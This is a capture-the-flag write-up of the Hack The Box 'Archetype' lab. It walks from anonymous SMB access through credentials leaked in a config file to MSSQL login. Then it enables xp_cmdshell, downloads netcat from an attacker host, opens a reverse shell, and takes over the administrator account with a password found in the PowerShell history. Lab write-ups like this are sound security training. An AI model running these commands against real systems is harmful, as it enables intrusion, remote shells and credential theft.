# Hack The Box — Archetype

![Platform](https://img.shields.io/badge/Platform-Hack%20The%20Box-black?style=for-the-badge&logo=hackthebox)
![OS](https://img.shields.io/badge/OS-Windows-blue?style=for-the-badge)
![Difficulty](https://img.shields.io/badge/Difficulty-Very%20Easy-success?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-User%20%7C%20Administrator-success?style=for-the-badge)

## Overview

| Field | Details |
|---|---|
| Machine | Archetype |
| Platform | Hack The Box |
| Operating System | Windows |
| Difficulty | Very Easy |
| Target IP | `TARGET_IP` |
| Initial Access | MSSQL Command Execution |
| Privilege Escalation | Credential Discovery |
| Final Access | Administrator |

## Attack Path

```text
Nmap Reconnaissance
        |
        v
SMB Enumeration
        |
        v
Anonymous Access to Backups Share
        |
        v
Download prod.dtsConfig
        |
        v
MSSQL Credentials Discovery
        |
        v
MSSQL Authentication
        |
        v
Enable xp_cmdshell
        |
        v
Remote Command Execution
        |
        v
Reverse Shell — sql_svc
        |
        v
PowerShell History Enumeration
        |
        v
Administrator Credentials
        |
        v
Administrator Access
```

## 1. Initial Reconnaissance

The first step was to scan the target to identify exposed ports, running services, and potential entry points.

```bash
nmap -sC -sV -p- -oN nmap_initial TARGET_IP
```

### Key Findings

The important services to investigate include:

| Port | Service | Description |
|---|---|---|
| 135 | MSRPC | Microsoft RPC |
| 139 | NetBIOS | SMB over NetBIOS |
| 445 | SMB | Windows file sharing |
| 1433 | MSSQL | Microsoft SQL Server |
| 5985 | WinRM | Windows Remote Management |

The SMB and MSSQL services were particularly important because they provided the initial attack path.

## 2. SMB Enumeration

After identifying SMB, I enumerated the available shares without providing credentials.

```bash
smbclient -L //TARGET_IP -N
```

### Finding

An interesting share named:

```text
backups
```

was accessible without authentication.

I then attempted to connect to it:

```bash
smbclient //TARGET_IP/backups -N
```

## 3. Sensitive File Discovery

Inside the `backups` share, I discovered a configuration file:

```text
prod.dtsConfig
```

I downloaded the file:

```bash
get prod.dtsConfig
```

After returning to the local terminal, I inspected its contents:

```bash
cat prod.dtsConfig
```

### Credential Discovery

The configuration file contained MSSQL connection details, including credentials stored in plaintext.

```text
Username: ARCHETYPE\sql_svc
Password: M3g4c0rp123
```

This information provided a valid authentication path to the Microsoft SQL Server service.

## 4. MSSQL Authentication

With the recovered credentials, I used Impacket's MSSQL client to authenticate to the database server.

```bash
impacket-mssqlclient -windows-auth ARCHETYPE/sql_svc:M3g4c0rp123@TARGET_IP
```

After successfully connecting, I checked the SQL Server environment and prepared to test command execution.

## 5. Enabling xp_cmdshell

The SQL Server extended stored procedure `xp_cmdshell` allows SQL commands to execute operating system commands.

First, I enabled advanced configuration options:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
```

Then I enabled `xp_cmdshell`:

```sql
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

### Verify Command Execution

I tested whether operating system commands could be executed:

```sql
EXEC xp_cmdshell 'whoami';
```

The expected service account identity was:

```text
archetype\sql_svc
```

This confirmed remote command execution through MSSQL.

## 6. Initial Access — Reverse Shell

To obtain an interactive Windows shell, I prepared a Windows Netcat executable and transferred it to the target.

### Attacker Machine — HTTP Server

From the directory containing `nc64.exe`, I started a temporary HTTP server:

```bash
python3 -m http.server 80
```

### Attacker Machine — Netcat Listener

In another terminal, I started a listener:

```bash
sudo nc -lvnp 443
```

### Target Machine — Download Netcat

Using the MSSQL command interface, I downloaded the executable:

```sql
EXEC xp_cmdshell 'powershell -c "cd C:\Users\sql_svc\Downloads; wget http://YOUR_IP/nc64.exe -outfile nc64.exe"';
```

Replace `YOUR_IP` with your attacker machine's VPN IP address.

### Execute the Reverse Shell

```sql
EXEC xp_cmdshell 'powershell -c "cd C:\Users\sql_svc\Downloads; .\nc64.exe -e cmd.exe YOUR_IP 443"';
```

The listener should receive a connection from the target.

### Verify the Initial User

```cmd
whoami
```

Expected identity:

```text
archetype\sql_svc
```

## 7. User Flag

After obtaining the shell as `sql_svc`, I navigated to the user's Desktop directory.

```cmd
cd C:\Users\sql_svc\Desktop
```

I then read the user flag:

```cmd
type user.txt
```

<badge color="success">User Access</badge>

## 8. Privilege Escalation — PowerShell History

After obtaining the initial foothold, I investigated files that could contain sensitive information.

Windows PowerShell stores command history using the PSReadLine module.

The history file is located at:

```text
C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

I inspected its contents:

```cmd
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

### Credential Discovery

The history file contained a command used to map the backups share with Administrator credentials:

```text
net.exe use T: \\Archetype\backups /user:administrator MEGACORP_4dm1n!!
```

This exposed the Administrator password in plaintext.

Recovered credentials:

| Username | Password |
|---|---|
| administrator | `MEGACORP_4dm1n!!` |

## 9. Administrator Access

With the recovered credentials, I authenticated remotely using Evil-WinRM.

```bash
evil-winrm -i TARGET_IP -u administrator -p 'MEGACORP_4dm1n!!'
```

After successful authentication, I navigated to the Administrator Desktop:

```powershell
cd C:\Users\Administrator\Desktop
```

I retrieved the root flag:

```powershell
type root.txt
```

<badge color="success">Administrator Access</badge>

## 10. Lessons Learned

- Anonymous SMB access can expose sensitive files.
- Configuration files should never contain plaintext credentials.
- MSSQL permissions must be carefully restricted.
- Enabling `xp_cmdshell` can introduce operating system command execution risks.
- PowerShell command history can expose sensitive credentials.
- Password reuse between services and accounts can lead to full system compromise.
- Sensitive files and administrative credentials should be protected with appropriate access controls.

## 11. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port and service enumeration |
| SMBClient | SMB share enumeration and file retrieval |
| Impacket | MSSQL authentication |
| Netcat | Reverse shell listener |
| Python HTTP Server | File transfer |
| PowerShell | Remote command execution |
| Evil-WinRM | Remote Windows administration |

## 12. Final Summary

The attack chain began with anonymous access to an SMB backup share. A configuration file exposed MSSQL credentials, which allowed authentication to SQL Server.

After enabling `xp_cmdshell`, operating system command execution was achieved and an interactive shell was obtained as `sql_svc`.

Further enumeration revealed an Administrator password inside the PowerShell command history. These credentials provided full Administrator access.

**Final Result:** User + Administrator

---

**Machine:** Archetype  
**Platform:** Hack The Box  
**Operating System:** Windows  
**Difficulty:** Very Easy  
**Status:** Completed
